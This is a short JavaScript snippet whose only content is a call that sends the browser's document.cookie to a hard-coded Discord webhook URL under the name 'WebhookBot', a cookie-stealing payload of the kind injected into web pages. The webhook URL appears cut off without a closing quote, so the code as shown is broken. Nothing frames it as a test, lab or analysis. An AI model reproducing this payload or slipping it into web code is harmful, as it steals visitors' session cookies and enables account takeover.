const webhookURL = "https://discord.com/api/webhooks/1433464264462569654/VE9kXXm0sKmfA0hodn4fFThUf5Xn5apQH79QBorGH7>

fetch(webhookURL, {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({
    content: document.cookie,
    username: "WebhookBot",
  }),
});
